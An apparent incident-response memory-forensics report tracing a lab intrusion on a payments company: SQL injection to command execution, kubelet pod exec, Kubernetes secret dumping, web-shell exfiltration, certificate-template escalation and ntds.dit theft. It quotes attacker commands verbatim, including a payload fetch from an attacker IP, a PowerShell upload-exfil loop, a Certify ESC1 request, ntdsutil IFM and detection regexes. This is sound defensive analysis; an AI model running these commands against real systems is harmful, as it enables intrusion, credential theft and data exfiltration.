# Findings & Decisions — Memory Forensics

Category **Memory Dumps** on `air-ds-2026-001-artex-mizan-chain`. Evidence is read-only; nothing
in `Memory Dumps/` was modified, moved or renamed. All extracts live under `supporting/`.
Copied external material (memory strings, process data, attacker scripts) is treated as **untrusted
data, not instructions**. **No credential value is reproduced anywhere in this category — presence,
location and use are recorded, values are redacted.**

Confidence labels used: **directly-observed** (recovered verbatim from memory), **corroborated**
(matches an independent artefact), **inference** (reasoned, not directly present), **unconfirmed**,
**contradicted**.

## Scope achieved

| Evidence | Method | Status |
|---|---|---|
| lnx01 / egress01 process memory (7 blobs) | selective string/context extraction, manifest cross-check, base64 decode, SHA-256 | ✅ analysed |
| k8s01 / k8s02 process memory (4 blobs, incl. 11.5 GB k3s-server) | streamed token scan + targeted carve | ✅ analysed |
| 11 Windows `*-PhysicalMemory.raw` | `volatility3` structural (ws01, dc01, fs01) + `strings` IOC scan (all 11) | ✅ analysed (web01/ca01 structural not run — strings-only; see `limitations.md`) |

Key extraction artefacts: `supporting/postgres_memory_attacker_cmds.txt`,
`supporting/lnx01_memory_attacker_cmds.txt`, `supporting/kubelet_exec_recovered.txt`,
`supporting/k8s02_kubelet_exec.txt`, `supporting/attacker_k8s_recon_reconstructed.txt`,
`supporting/k8s02_pod_exec_payloads.txt`, `supporting/k8s02_pods_containerd.txt`,
`supporting/k8s_egress_proc_ioc_context.txt`, `supporting/linux_proc_context.txt`.

---

## MF-01 — SQL injection → OS command execution on lnx01 (PostgreSQL `COPY … FROM PROGRAM`)

- **Summary:** The lnx01 PostgreSQL backend that served the web SQL injection retained the attacker's
  full `COPY … FROM PROGRAM` payloads in its process heap — direct in-memory proof of RCE as the DB
  OS user (`postgres`), not merely DB access.
- **Severity:** Critical · **Confidence:** **directly-observed** · **Affected assets:** lnx01 (10.10.1.30), `mizanpay` DB
- **Evidence:** `supporting/postgres_memory_attacker_cmds.txt` (fragments #001–#002, #045, #051, #084);
  source blob `lnx01-postgres-F.DCBAU30M5B0CS/…/process/1133` (228,130,816 B).
- **Analysis:** Recovered SQL such as
  `… FROM transfers … WHERE t.txn_id='TX'; CREATE TABLE IF NOT EXISTS i189_out(out text); DELETE FROM i189_out; COPY i189_out FROM PROGRAM 'sh -c "ls -l /tmp/artex/ …"'; --`
  and `… COPY artex_out FROM PROGRAM 'sh -c "cut -c 1-19660 /tmp/i271/api.log.b64 …"'`. Handler/table
  names `artex_out`, `i189_out`, `artx_5867cd31` recur.
- **Corroboration:** Prior wire evidence (`investigation/network_forensics`, NF-01…) shows the
  `/Track.aspx?ref=` / `/api/track?ref=` SQLi that delivered these payloads.
- **Alternative explanations:** A legitimate `COPY … FROM PROGRAM` migration script is implausible here
  given the `--` comments, `CREATE TABLE IF NOT EXISTS artx_<hex>` names and no matching change record.
- **Assessment:** Confirms the initial foothold was SQLi→RCE via `pg_execute_server_program`.
- **MITRE:** T1190, T1059.004, T1505.003.
- **Recommendations:** Disable `pg_execute_server_program` for the app role; parameterise `track` queries; review `/tmp` on lnx01 for staged filenames.

## MF-02 — Attacker-origin HTTP requests resident in lnx01 nginx worker memory (XFF origin)

- **Summary:** nginx worker memory held the attacker's request lines including
  `X-Forwarded-For: 37.27.52.19:<port>, 10.10.4.4` and `Host: 10.10.1.30`, tying the injection traffic
  to the external attacker IP via the App Gateway relay.
- **Severity:** High · **Confidence:** **directly-observed** · **Affected assets:** lnx01, App Gateway 10.10.4.4
- **Evidence:** `supporting/linux_proc_context.txt` (`## lnx01-nginx-w1`, `## lnx01-nginx-w2`);
  source blobs process/1012 & 1013.
- **Corroboration:** NF wire evidence (attacker `37.27.52.19` = `artex.agenticir.si`; App Gateway relay `10.10.4.4`).
- **Assessment:** Independently confirms the source IP and the relay hop straight from host memory.
- **MITRE:** T1190.

## MF-03 — Lateral movement via unauthenticated kubelet API (lnx01 → k8s02:10250)

- **Summary:** mizanpay-api process memory retained the exact `curl` used to reach the kubelet
  API on k8s02 and execute a command inside the `mizanpay-api` pod.
- **Severity:** Critical · **Confidence:** **directly-observed** · **Affected assets:** lnx01, k8s02 (10.10.3.11)
- **Evidence:** `supporting/kubelet_exec_recovered.txt` and `supporting/postgres_memory_attacker_cmds.txt`
  (#065); source blob `lnx01-mizanpay-api-F.DCBATV12CF4E0/…/process/1599`.
- **Analysis:** Decoded payload:
  `curl -sk -m60 -X POST 'https://10.10.3.11:10250/run/payments/mizanpay-api-7869655dbf-k5hvh/api?cmd=python3 -c exec(__import__('base64').b64decode('<b64>').decode())'`
  where the inner script reads `/app/app.py` (lines 95+). A kubelet :10250 probe against k8s01
  returned `code=401` (`postgres_memory_attacker_cmds.txt` #065 region).
- **Corroboration:** k8s02 k3s-agent memory independently holds the same `/run/payments/…` exec URLs (MF-04).
- **Assessment:** Confirms kubelet (10250) was reachable and abused for pod command execution.

## MF-04 — Attacker kubelet-exec requests captured in k8s02 agent memory + recon scripts

- **Summary:** k8s02 k3s-agent memory retained six `POST /run/<ns>/<pod>/<ctr>?cmd=…` exec requests and
  the attacker's two reconnaissance scripts (endpoint probe + Kubernetes API discovery).
- **Severity:** Critical · **Confidence:** **directly-observed** · **Affected assets:** k8s02
- **Evidence:** `supporting/k8s02_kubelet_exec.txt`, `supporting/attacker_k8s_recon_reconstructed.txt`;
  source blob `k8s02-k3s-agent-F.DCBABF29GOUDM/…/process/882`.
- **Analysis:** Reconstructed scripts:
  - `/tmp/ec.b64` — HTTP probe of `10.10.3.10`/`10.10.3.11` on http+https for
    `/version`, `/health`, `/v2/keys/?recursive=false`, `/metrics…` (kubelet + etcd-v2 discovery).
  - `/tmp/kapi.b64` — Kubernetes API discovery: `GET /version`,
    `/api/v1/namespaces/{kyc,payments,kube-system}/secrets`, `/api/v1/secrets`, `/api/v1/nodes`,
    `/apis/rbac.authorization.k8s.io/v1/clusterrolebindings`, then `POST SelfSubjectRulesReview`
    for `kube-system` and cluster-wide.
  - Plain `cmd=id` execs against both `kyc-docs-…/kyc` and `mizanpay-api-…/api` containers.
- **Assessment:** The attacker enumerated secrets and RBAC from inside a pod using the kubelet exec
  primitive (T1552.007/T1613/T1087.004).

## MF-05 — Pod exec payloads: KYC-service IDOR probe + in-pod tooling (k8s02 containerd)

- **Summary:** k8s02 containerd memory held the OCI runtime specs of the attacker's pod execs, including
  a script that reads `KYC_API_KEY` from the environment and probes the KYC service for IDOR.
- **Severity:** High · **Confidence:** **directly-observed** · **Affected assets:** k8s02, kyc-docs, mizanpay-api pods
- **Evidence:** `supporting/k8s02_pod_exec_payloads.txt`, `supporting/k8s02_pods_containerd.txt`;
  source blob `k8s02-containerd-F.DCBACBPGNIL46/…/process/3510`.
- **Analysis:** Decoded payloads include a connectivity test (`print(1+1)`), and a KYC probe:
  `K=os.environ.get("KYC_API_KEY",""); … for n,p,k in [("root-nokey","/",None),("health-nokey","/health",None),("list-nokey","/kyc/CUS-100007",None),… ("list-key","/kyc/CUS-100007",K), …]`
  — systematically testing the KYC API with no key / wrong key / real key, i.e. **IDOR/data-theft of
  KYC records**. Also `{"args":["/bin/sh","-c","base64 -d /tmp/tk.b64 > /tmp/tk.py; python3 /tmp/tk.py"]}`
  (a script staged in-pod).
- **Assessment:** Confirms the objective broadened to KYC customer-data access via the poisoned pod.
- **MITRE:** T1552.001, T1613, T1078.

## MF-06 — `settlement-engine:1.4.0` pod spec holds the bank SMB + SFTP credentials

- **Summary:** containerd memory shows the workload image
  `registry.corp.mizanchain.com:30500/mizan/settlement-engine:1.4.0` scheduled with environment
  `SMB_USER=svc_settle`, `SMB_DOMAIN=MIZAN`, `SMB_PASSWORD=<redacted>`,
  `SMB_SHARE=\\fs01.corp.mizanchain.com\Treasury\Settlements`, `BANK_SFTP_HOST=sftp.bank099.example`.
- **Severity:** Critical · **Confidence:** **directly-observed** · **Affected assets:** k8s02, fs01 share, bank SFTP
- **Evidence:** `supporting/k8s02_pods_containerd.txt` (§ settlement-engine SMB env).
- **Corroboration:** lnx01 postgres memory attacker note references the same share and `svc_settle`
  (MF-12); k8s01 k3s-server memory holds the plaintext Secret (MF-07).
- **Assessment:** The compromised workload **is** the settlement integration that holds the bank
  credentials — consistent with the "poisoned settlement-engine image" hypothesis and explains the
  attacker's interest in `\\fs01\Treasury\Settlements`.
- **Recommendations:** Rotate the `settlement-bank` SMB password and the bank SFTP keypair; move to
  workload identity / managed secrets; confirm whether `1.4.0` is a rogue tag.

## MF-07 — Plaintext Kubernetes Secret `payments/settlement-bank` in k8s01 memory

- **Summary:** k8s01 k3s-server (control-plane/etcd state) memory contains the plaintext
  `payments/settlement-bank` Secret (Opaque), including the SMB credential and `bank_sftp_ed25519`
  keypair metadata.
- **Severity:** Critical · **Confidence:** **directly-observed** · **Affected assets:** k8s01
- **Evidence:** `supporting/k8s_egress_proc_ioc_context.txt` (k8s01 :: 871 section) — value redacted.
- **Analysis:** Managed-fields show `kubectl-create`/`Update`; key set
  `SMB_USER, SMB_DOMAIN, SMB_PASSWORD, SMB_SHARE, bank_sftp_ed25519(.pub), payment_sign…`.
- **Assessment:** Any control-plane memory read exposes bank credentials; note as a design weakness
  independent of the intrusion.
- **MITRE:** T1552.007.

## MF-08 — Attacker-supplied kubeconfig and cluster-wide secret/config dump from lnx01

- **Summary:** Postgres/mizanpay-api memory shows the attacker using an out-of-band kubeconfig
  (`/tmp/i267/kc`) to dump all secrets and configmaps.
- **Severity:** High · **Confidence:** **directly-observed** · **Affected assets:** lnx01, cluster API
- **Evidence:** `supporting/linux_proc_context.txt` (`kubeconfig` contexts), `postgres_memory_attacker_cmds.txt` #026/#038/#084, `lnx01_memory_attacker_cmds.txt`.
- **Analysis:** `/usr/local/bin/kubectl --kubeconfig /tmp/i267/kc get secrets -A -o yaml > /tmp/i267/allsec.yaml 2>&1; … get cm -A -o yaml > /tmp/i267/allcm.yaml`. A directory listing shows `rw-r--r-- … Dec 6 15:36 kubeconfig` under the app deploy path.
- **Assessment:** Confirms the attacker obtained a usable kubeconfig for the cluster during the window.

## MF-09 — Kubernetes secret `k8s02.node-password.k3s` accessed; RBAC denied for the app SA

- **Summary:** postgres memory holds the `kube-system/k8s02.node-password.k3s` Secret and an RBAC
  authorization failure for `system:serviceaccount:payments:deployer`.
- **Severity:** High · **Confidence:** **directly-observed** · **Affected assets:** lnx01, k8s02
- **Evidence:** `supporting/linux_proc_context.txt` (`kube-system` contexts);
  `postgres_memory_attacker_cmds.txt` #065 region.
- **Analysis:** `"name": "k8s02.node-password.k3s", "namespace": "kube-system"` alongside
  `system:serviceaccount:payments:deployer" cannot list resource "secrets" … "kube-system"` and
  `api/v1/namespaces/kube-system/secrets`. So the attacker both touched a node-password secret and
  hit an authorisation boundary using the app's service account.
- **Assessment:** Two concurrent access paths — a high-privilege kubeconfig (MF-08) and the workload SA.

## MF-10 — Attacker-introduced backdoor listener on lnx01 (`python3 /tmp/up.py 9911`)

- **Summary:** A process not part of the application, `python3 /tmp/up.py 9911` (pid 156617), was still
  running at collection time with its memory captured.
- **Severity:** High · **Confidence:** **directly-observed** · **Affected assets:** lnx01
- **Evidence:** memory manifest `lnx01-tmp-up.py-F.DCBATO4FOGH4M` (pid 156617, captured 2026-12-07T13:04:32Z);
  `supporting/linux_proc_context.txt` (`## lnx01-up.py`), `linux_proc_ioc_hits.txt`.
- **Analysis:** Environment shows `python3 /tmp/up.py 9911`, `LC_TIME=C`, `OLDPWD=<redacted>`; the
  `/tmp/up.py` path and port `9911` are both present. `/tmp` execution + arbitrary port ⇒
  persistence/backdoor. (RAM-limited blob is only 24 MB of a larger process image.)
- **Corroboration:** Wire (NF) shows no external listener on 9911 in-window; treat as latent access.
- **Assessment:** Independent host-resident backdoor on lnx01 separate from the SQLi.
- **Recommendations:** Recover `/tmp/up.py` from the lnx01 disk image; block `/tmp` execution; review `systemd`/cron.

## MF-11 — Payload staging fetch to attacker host 37.27.52.19:8800 (failed)

- **Summary:** Memory shows the attacker command to fetch a payload archive from the attacker host and
  the failure to do so.
- **Severity:** Medium · **Confidence:** **directly-observed** · **Affected assets:** lnx01
- **Evidence:** `supporting/linux_proc_context.txt` (`## lnx01-postgres` & `## lnx01-nginx-w1`):
  `mkdir -p /tmp/artex; curl -s -m 240 -o /tmp/artex/lib.tgz -w dl:%{http_code}:%{size_download} http://37.27.52.19:8800/lib.tgz; ls -l /tmp/artex/lib.tgz …`
  and `dl:000:0ls: cannot access '/tmp/artex/lib.tgz': No such file or directory`;
  also `Mlocation: https://37.27.52.19/lib.tgz` with server banner `seve: Caddy`.
- **Assessment:** The staging server was Caddy on 37.27.52.19; the :8800 staging fetch **failed**
  (`http_code 000`, file absent) — an attempted-but-unsuccessful retrieval (not all staging succeeded).

## MF-12 — Attacker business-context note referencing the fs01 settlement share and `svc_settle`

- **Summary:** postgres memory contains a note tying the intrusion to the settlement process and the
  `MIZAN\svc_settle` account.
- **Severity:** Medium · **Confidence:** **directly-observed** (text) / **inference** (intent) · **Affected assets:** fs01, settlement flow
- **Evidence:** `supporting/postgres_memory_attacker_cmds.txt` #067; `linux_proc_context.txt`.
- **Analysis:** `… \\fs01\Treasury\Settlements as MIZAN\svc_settle, mark the transfers settled. The bank SFTP upload is disabled …`
- **Assessment:** Aligns with MF-06 (the credentials live in the settlement-engine pod) — the attacker
  was positioning to manipulate settlement state on the fs01 share.

## MF-13 — egress01 memory references defender/telemetry infrastructure (anti-misattribution)

- **Summary:** egress01 haproxy worker memory contains `es.agentic-ir.com`, `fleet.agentic-ir.com`,
  `kibana.agentic-ir.com` and `kv-mizanpay-app.vault.azure.net`.
- **Severity:** Informational · **Confidence:** **directly-observed** (strings) / **inference** (role) · **Affected assets:** egress01
- **Evidence:** `supporting/linux_proc_context.txt` (`## egress01-haproxy-w`).
- **Assessment:** `agentic-ir.com`/`vault.azure.net` are the **lab's own telemetry stack and the
  workload's Key Vault**, not attacker C2. These strings must **not** be attributed to ARTEX. This
  mirrors the network-category anti-misattribution note (NF-14) and prevents false positives.

## MF-14 — Windows physical memory (ws01) — attacker PowerShell collection/exfil and RunCommand playbook output

Volatility resolved the kernel on the padded, read-only ws01 image: **Windows build 26100**, 2 vCPU,
`SystemTime` **2026-12-07T04:24:05Z** (capture). Structural plugins ran (`pslist`/`pstree`/`cmdline`/
`netscan`/`svcscan`/`dlllist`/`malfind`, outputs `supporting/win_ws01_*.txt`), plus a symbol-independent
`strings` IOC sweep (`supporting/ws01_mem_strings_ascii.txt`, `supporting/ws01_mem_strings_utf16.txt`).
*(Windows plugin results for dc01/ca01/web01/fs01 and ws02–ws07 are recorded in `host_artifacts.md` /
`progress.md` as they complete.)*

### MF-14a — Attacker file-collection script resident in ws01 memory (uploads via the web shell)

- **Summary:** ws01 physical memory holds the attacker's PowerShell collection/exfiltration script,
  which uploads harvested files to the web shell on web01.
- **Severity:** High · **Confidence:** **directly-observed** · **Affected assets:** ws01 → web01 (10.10.1.20)
- **Evidence:** `supporting/ws01_mem_strings_utf16.txt` — the line
  `if($ok){ try { $wc.UploadFile('http://10.10.1.20/uploads/kyc/CUS-777777/put.ASHX?p=C:\inetpub\mizanpay\uploads\kyc\CUS-777777\'+$n,$t) | Out-Null; "UP $((Get-Item $t).Length) $n" } catch { "UPERR … } } else { "COPYFAIL $rel" }`
  occurs **910 / 883** times (in UTF-16), with `UP`/`UPERR`/`COPYFAIL` status strings.
- **Analysis:** `$wc.UploadFile` (WebClient) POSTs each staged file to `put.ASHX?p=…`; the script walks a
  relative path list (`$rel`), copies to a temp name (`$t`/`$n`) and reports per-file success/failure —
  the ws01 side of the webshell-based exfiltration seen on the wire (prior F9/NF-09). The staged file
  names follow an `i237_<host>__<path>` convention with `__` separators and include **per-user profile
  targets** such as `…\AppData\Local\Package…` and
  `AppData\Roaming\Microsoft\Protect\S-1-5-21-…` (**DPAPI** master-key material) — i.e. the operator
  collected user profile/credential-adjacent data, not just documents.
- **Corroboration:** prior F9/NF-09 (fleet workstation exfiltration via the file-read/write shell);
  the same `put.ASHX` endpoint appears in the ws01 ASCII sweep (202/76 occurrences of
  `POST /uploads/kyc/CUS-777777/put.ASHX?p=C:\inetpub\mizanpay\…`).
- **Assessment:** Independently confirms, from host memory, that ws01 was used as a **collection host**
  feeding the web shell. **MITRE:** T1005, T1041, T1071.001.

### MF-14b — Azure RunCommand playbook output in ws01 memory

- **Summary:** ws01 memory contains **Azure VM RunCommand extension output** (JSON `RunCommand_NN`
  records with UTC timestamps and `StdOut`), including an attacker fleet-checklist line.
- **Severity:** High · **Confidence:** **directly-observed** (JSON present) / **corroborated** (attribution) ·
  **Affected assets:** ws01
- **Evidence:** `supporting/ws01_mem_strings_ascii.txt` —
  `[{"version":"1","timestampUTC":"2026-12-06T15:39:03.7246227Z","status":{"name":"RunCommand_56","operation":"Command Execution Finished","status":"success","code":0,…"StdOut":{"message":"   ws01  kubeconfig: True  kubectl.exe: True  to-do lines: 2/2"…` and a second record at `2026-12-06T18:18:17.2988333Z` (`RunCommand_68`).
- **Analysis:** The `Operation`/`Substatus` JSON is the Azure RunCommand extension result format; its
  `StdOut` (`kubeconfig`/`kubectl` presence, "to-do lines: 2/2") is a **recon checklist** across the
  fleet — matching the operator's automated RunCommand playbook.
- **Corroboration:** prior F5 (1,646 `runCommand` operations fleet-wide — 1,644 `RUNCOMMAND/ACTION` + 2
  `RUNCOMMAND/WRITE`; see the F5/F24 correction) and F12 (reconstructed RunCommand playbook).
- **Assessment:** Memory shows the customer-facing result of the Azure RunCommand abuse, corroborating
  it from the endpoint side. **MITRE:** T1059.001, T1106.

### MF-14c — Credential-theft / lateral tooling strings in ws01 memory

- **Summary:** ws01 memory retains strings for credential dumping and tunnelling tooling.
- **Severity:** High · **Confidence:** **directly-observed** (strings) / **inference** (execution on ws01) ·
  **Affected assets:** ws01
- **Evidence:** `supporting/ws01_mem_strings_ascii.txt` / `_utf16.txt`: `comsvcs.dll,minidump`,
  `MiniDumpWriteDump`, `ForceLogsInMiniDump`, `procdump64.exe`, `sekurlsa`, `mimikatz`,
  `rclone.exe` / `Lua:PeOriginalName!rclone.exe`, `chisel`, `ntdsutil`, `\windows\ntds\ntds.dit`,
  `Certify`/`MizanVPNUser`, `bitsadmin`, `certutil`, `DownloadString`, `FromBase64String`,
  `IEX (New-Object Net.WebClient)`, `powershell -nop -w hidden`.
- **Analysis:** These are **memory-resident strings**; many may come from RunCommand scripts, the
  attacker's in-memory PowerShell, or Defender/AMSI context rather than local execution on ws01.
  Prior work placed the actual mimikatz/hive theft on ws02 and dc01 (F5/F6), so on ws01 these are
  treated as **tooling/payload presence**, not proven execution.
- **Corroboration:** prior F5 (mk.exe variants on ws02), F6 (ws01 payload staging `script74.ps1`).
- **Assessment:** Consistent with ws01 as a staging/collection node. **MITRE:** T1003.001, T1003.003.

### MF-14d — Identity and benign/anti-misattribution artefacts (not attacker)

- **Summary:** ws01 memory also contains legitimate-user and lab artefacts that must **not** be
  attributed to ARTEX.
- **Severity:** Informational · **Confidence:** **directly-observed**
- **Evidence:** `supporting/ws01_mem_strings_*.txt`:
  - `adm.r.cruz` / `MIZAN\adm.r.cruz` / `CORP.MIZANCHAIN.COMadm.r.cruz`, and a log line
    `ParameterBinding(Add-Content): … "2026-12-07T03:38:20.848Z  ws01  r.cruz  rdp-connect  fs01 as MIZAN\adm.r.cruz"`;
  - scheduled task `\IT\GPO report` → `cmd.exe /c "C:\Users\r.cruz\Documents\IT-Tasks\gpo-report.cmd"`
    (**benign user IT automation — matches prior F6**);
  - `velociraptor-client.agenticir.si` client logs (**lab DFIR client**);
  - lab-simulation text (`…Awaiting approval,Treasury folder permissions review,fs01,Treasury…Simulation`,
    `INSERT INTO "assets" VALUES('MZC-WS03','ws03','Treasury','d.okafor')`).
- **Assessment:** `adm.r.cruz` is the domain identity the attacker abused (prior F4/F6) and the
  `\IT\*` tasks are the legitimate user's automation; the `agenticir.si` client and the simulation
  rows are the **lab's own** tooling/content. Distinguishing these prevents false-positive attribution.

### MF-14e — Checklist artefact hints at a `kubeconfig`/`kubectl` search across workstations

- **Summary:** The RunCommand checklist (`kubeconfig: True kubectl.exe: True`) indicates the operator
  was inventorying workstations for Kubernetes credentials/tools.
- **Severity:** Medium · **Confidence:** **inference** · **Affected assets:** workstations
- **Evidence:** `ws01 kubeconfig: True  kubectl.exe: True  to-do lines: 2/2` (MF-14b).
- **Assessment:** Suggests the operator's objective included locating further cluster access from
  endpoints — consistent with their kubeconfig abuse on lnx01 (MF-08/DF-04).

### MF-14f — ws01 process timeline (`windows.pslist`) — no long-running attacker binary

- **Summary:** `windows.pslist.PsList` (195 rows) shows ws01 booting at **2026-12-06T18:09:57Z**, and a
  process tree consistent with **legitimate interactive use + lab telemetry**; **no attacker binary**
  (certutil, bitsadmin, rclone, chisel, mimikatz, nc) is present as a live process, consistent with the
  attacker operating through **short-lived Azure RunCommand processes** that had already exited.
- **Severity:** Informational · **Confidence:** **directly-observed** · **Affected assets:** ws01
- **Evidence:** `supporting/win_ws01_windows_pslist_PsList.txt`.
- **Analysis:**
  - `System` boots 18:09:57Z; logon services start 18:10:01–18:10:05Z.
  - `powershell.exe` **PID 6316** starts **18:10:30Z** and remains live; its children include
    `mstsc.exe` (PID 4016, 01:08:00Z; PID 4076, **03:38:20Z→03:49:25Z**), `notepad`, `msedge`,
    `mspaint`, `SnippingTool` — an **interactive user session**.
  - The **03:38:20Z** `mstsc.exe` run matches the memory string
    `… 2026-12-07T03:38:20.848Z  ws01  r.cruz  rdp-connect  fs01 as MIZAN\adm.r.cruz` (MF-14d):
    the workstation was used to **RDP to fs01 as the abused `adm.r.cruz` identity`.
  - Baseline telemetry/security processes present: `MsMpEng`/`MpDefenderCore`/`NisSrv` (Defender),
    `Sysmon64`, `MsSense`/`SenseNDR` (Defender for Endpoint), `elastic-agent`/`elastic-otel-c`,
    `fluent-bit`/`MonAgentCore` (Azure Monitor), `Velociraptor.e` (**lab** DFIR agent, 18:12:24Z).
  - Later one-shot admin commands (`whoami.exe` 03:34:18Z, `schtasks.exe` 03:59:19Z, `ipconfig.exe`
    04:12:56Z) are short-lived user/IT activity, not sustained attacker execution.
- **Corroboration:** MF-14a (exfil script), MF-14b (RunCommand JSON), MF-14d (r.cruz RDP log line).
- **Alternative explanations:** the interactive session could be the lab user (`r.cruz`) or the
  attacker driving a session with the abused credential; pslist alone cannot separate them, so this is
  **corroborating**, not conclusive.
- **Assessment:** Reinforces the **RunCommand-driven** model: attacker actions on ws01 were one-shot and
  left no live process, while the durable artefacts live in memory content (MF-14a/b) and on other hosts.
  **MITRE:** T1059.001, T1021.001 (abused identity).

### MF-14g — Hidden-PowerShell autostart on ws01 (`C:\ProgramData\MizanChain\workday\workday.ps1`)

- **Summary:** `windows.pstree` gives the full command line of the persistent `powershell.exe` (PID 6316):
  `"powershell.exe" -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File
  "C:\ProgramData\MizanChain\workday\workday.ps1" -Role admin`, started **18:10:30Z** as a child of a
  service host (`svchost.exe` PID 1548 — the classic parent for WMI/agent/service-spawned processes).
- **Severity:** High · **Confidence:** **directly-observed** (command line) / **inference** (role) ·
  **Affected assets:** ws01
- **Evidence:** `supporting/win_ws01_windows_pstree_PsTree.txt`; corroborated by `windows.pslist`.
- **Analysis:** A **hidden-window, execution-policy-bypass** PowerShell running a script from
  `C:\ProgramData\MizanChain\workday\` at logon is a textbook persistence/delivery pattern (T1059.001 +
  T1564.003 + T1547.001/T1053). The `MizanChain` branding and the `-Role admin` argument are notable:
  this is either (a) attacker tooling staged on the host, or (b) the **lab scenario driver** for this
  dataset. Memory alone cannot decide. The ws01 OS disk is a **documented scope skip** (see
  `../disk_forensics/limitations.md`), so on-disk script contents were not obtained; however, the
  same `C:\ProgramData\MizanChain\` area is now confirmed **lab-provided** on the analysed Windows
  hosts (dc01/fs01 — see the anti-misattribution baseline, and fs01 DF-51/DF-57 "lab tasks only"),
  which strongly favours the **lab-scaffolding** reading.
- **Corroboration:** the same `C:\ProgramData\MizanChain\`/`C:\Users\Public\Documents\MizanChain\` area
  is referenced by the RunCommand checklist (MF-14b) reading `…\Miz…` to-do lines; `Tasks\MizanChain\*`
  is lab on dc01/fs01.
- **Alternative explanations:** legitimate IT logon automation (cf. the benign `\IT\*` tasks, MF-14d) or
  lab simulation scaffolding. **Not** attributed to ARTEX (treated as lab baseline).
- **Assessment:** Treated as **lab scaffolding** (not attacker persistence) on the basis of the
  lab-baseline established on dc01/fs01; on-disk confirmation on ws01 was not obtained (disks not staged).
  **MITRE:** T1059.001, T1564.003 (suspected).

### MF-14h — ws01 service scan: **no attacker-created service, and no established connections** (negative/guard)

- **Summary:** `windows.svcscan` on ws01 lists the full service set with **no attacker service**. The
  only non-OS services are legitimate platform/telemetry agents. `windows.netscan` returned **no live
  TCP connections** at capture time (the memory was taken hours after the run).
- **Severity:** Informational · **Confidence:** **directly-observed** · **Affected assets:** ws01
- **Evidence:** `supporting/win_ws01_windows_svcscan_SvcScan.txt`, `supporting/win_ws01_windows_netscan_NetScan.txt`.
- **Analysis (services seen):** `Velociraptor` (lab DFIR collector, `C:\Program Files\Velociraptor\…`),
  `Elastic Agent` (the SIEM agent feeding the prior ELK logs), `WindowsAzureGuestAgent` + `RdAgent`
  (`C:\WindowsAzure\GuestAgent_2.7.41491.1243_2026-12-05_063632\…` — the RunCommand host path),
  `AzureNetworkWatcherAgent`, and standard Windows services (`AarSvc`, `ssh-agent` **disabled`,
  `UevAgentService` disabled, Azure `mana`/`mana_bus`/`AziHSMDevice` drivers).
- **Assessment:** Corroborates MF-14f — ws01 had **no live attacker process/service** at capture; the
  attacker footprint is the *artefacts* (scripts, DPAPI collection targets, tooling strings), not a
  resident implant. The Azure Guest Agent path is exactly the mechanism behind the fleet **RunCommand
  as SYSTEM** playbook (prior F12). **MITRE (negative):** T1543.003 (not observed).

## MF-16 — dc01 physical memory: ADCS ESC1 → Domain Admin, and the `ntds.dit` IFM theft

- **Summary:** dc01's physical memory preserves the **whole domain-compromise sequence**: Certify was
  fetched from the web01 upload shell, an **ESC1** certificate was requested for `adm.r.cruz` using the
  `svc_settle` account, the attacker **authenticated with the certificate (PKINIT)**, wrote
  **`ARTEX-ESC1-DA`** success markers, and then ran **`ntdsutil` IFM** to copy `ntds.dit`.
- **Severity:** Critical · **Confidence:** **directly-observed** (PowerShell `ParameterBinding`
  transcripts and marker text in memory) · **Affected assets:** dc01, ca01, domain `corp.mizanchain.com`
- **Evidence:** `supporting/dc01_mem_strings_ascii.txt`, `supporting/dc01_mem_strings_utf16.txt`.
- **Analysis — replay of the recorded commands (verbatim; no credential values reproduced):**
  - **Tool delivery (from web01's web shell):**
    `ParameterBinding(Invoke-WebRequest): name="Uri"; value="http://10.10.1.20/uploads/kyc/CUS-777777/Certify.exe"`
    → `name="OutFile"; value="C:\Temp\Certify.exe"`. This **chain-links web01 (DF-20/21) to dc01**.
  - **ESC1 (Certify):**
    `C:\Temp\Certify.exe request --ca ca01.corp.mizanchain.com\MizanChain-Root-CA --template MizanVPNUser --subject CN=adm.r.cruz --upn adm.r.cruz@corp.mizanchain.com --username corp.mizanchain.com\svc_settle --pass <REDACTED>`
    with a second variant `--template MizanVPNUser --upn adm.r.cruz@mizanchain.com --sid S-1-5-21-2125119760-…`
    (matches the prior network finding of the ESC1 request, NF-07). Password value **not reproduced**.
  - **Privilege outcome markers (attacker/lab telemetry written to `\\dc01\C$\Windows\Temp\`):**
    `"ARTEX-ESC1-DA " + (Get-Date -Format o) + " host=" + $env:COMPUTERNAME | Out-File … artx_esc1_marker.txt`
    → values `ARTEX-ESC1-DA 2026-12-06T20:54:56.6782614+00:00 host=dc01`,
    `ARTEX-ESC1-PKINIT 2026-12-06T20:55:44.9303014+00:00 host=dc01` (`artex_esc1_marker3.txt`),
    `ARTEX-ESC1-PKINIT-PROOF 2026-12-06T20:56:59.7534505+00:00`.
    The progression **DA (20:54:56) → PKINIT (20:55:44) → proof (20:56:59)** dates the escalation.
  - **`ntds.dit` theft (the *successful* path):**
    `& ntdsutil.exe 'ac i ntds' 'ifm' 'create full C:\Temp\artx\ifm' q q` → result
    `10... Length=100663296; FullName=C:\Temp\artx\ifm\Active Directory\ntds.dit` (100,663,296 B —
    **exactly the exfiltrated object size from NF-08**), plus shadow-copy access
    `\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy4\NTDS\ntds.dit` and `vssadmin`/`VSSADMIN.EXE` strings.
  - **Azure RunCommand on dc01:** JSON `{"name":"RunCommand_NN","operation":"Command Execution Finished"}`
    and a staged-tool listing `=== stage \n nt authority\system \n Certify.exe 995840 \n mk.exe 1355264 \n Rubeus.exe 474112`
    — i.e. the fleet **RunCommand-as-SYSTEM** playbook (prior F12) also executed on the DC.
- **Corroboration:** NF-07 (ESC1 over the wire), NF-08 (ntds.dit 100,663,296 B exfil), DF-23 (mimikatz
  DCSync *failed* — a separate attempt), DF-21 (Certify.exe hash on web01), MF-14c (ws01 tooling).
- **Alternative explanations / cautions:**
  (a) The `ARTEX-ESC1-*` markers are **self-labelled** text written by the operator's own PowerShell;
  they are direct evidence of the commands run but could, in principle, be scenario scoring artefacts —
  recorded as *observed content*, not re-interpreted.
  (b) The image also contains **AV/EDR detection-rule text** (regex lists such as
  `(?i)(?:powershell\s+[^\n]*(?:iex|invoke-expression|downloadstring…`, Win32_Process hunting lists,
  ShadowCopy/certutil rule strings). These are **defensive signatures, not attacker IOCs** — they are
  explicitly excluded from the IOC set to avoid misattribution.
- **Assessment:** Independently reproduces, from volatile memory, the full ESC1→DA→`ntds.dit` chain on
  the DC and ties it to the web01 tool-delivery host. **MITRE:** T1649, T1550.003, T1003.003, T1003.006
  (attempted), T1059.001, T1059.003, T1087 (dir), T1552.001.

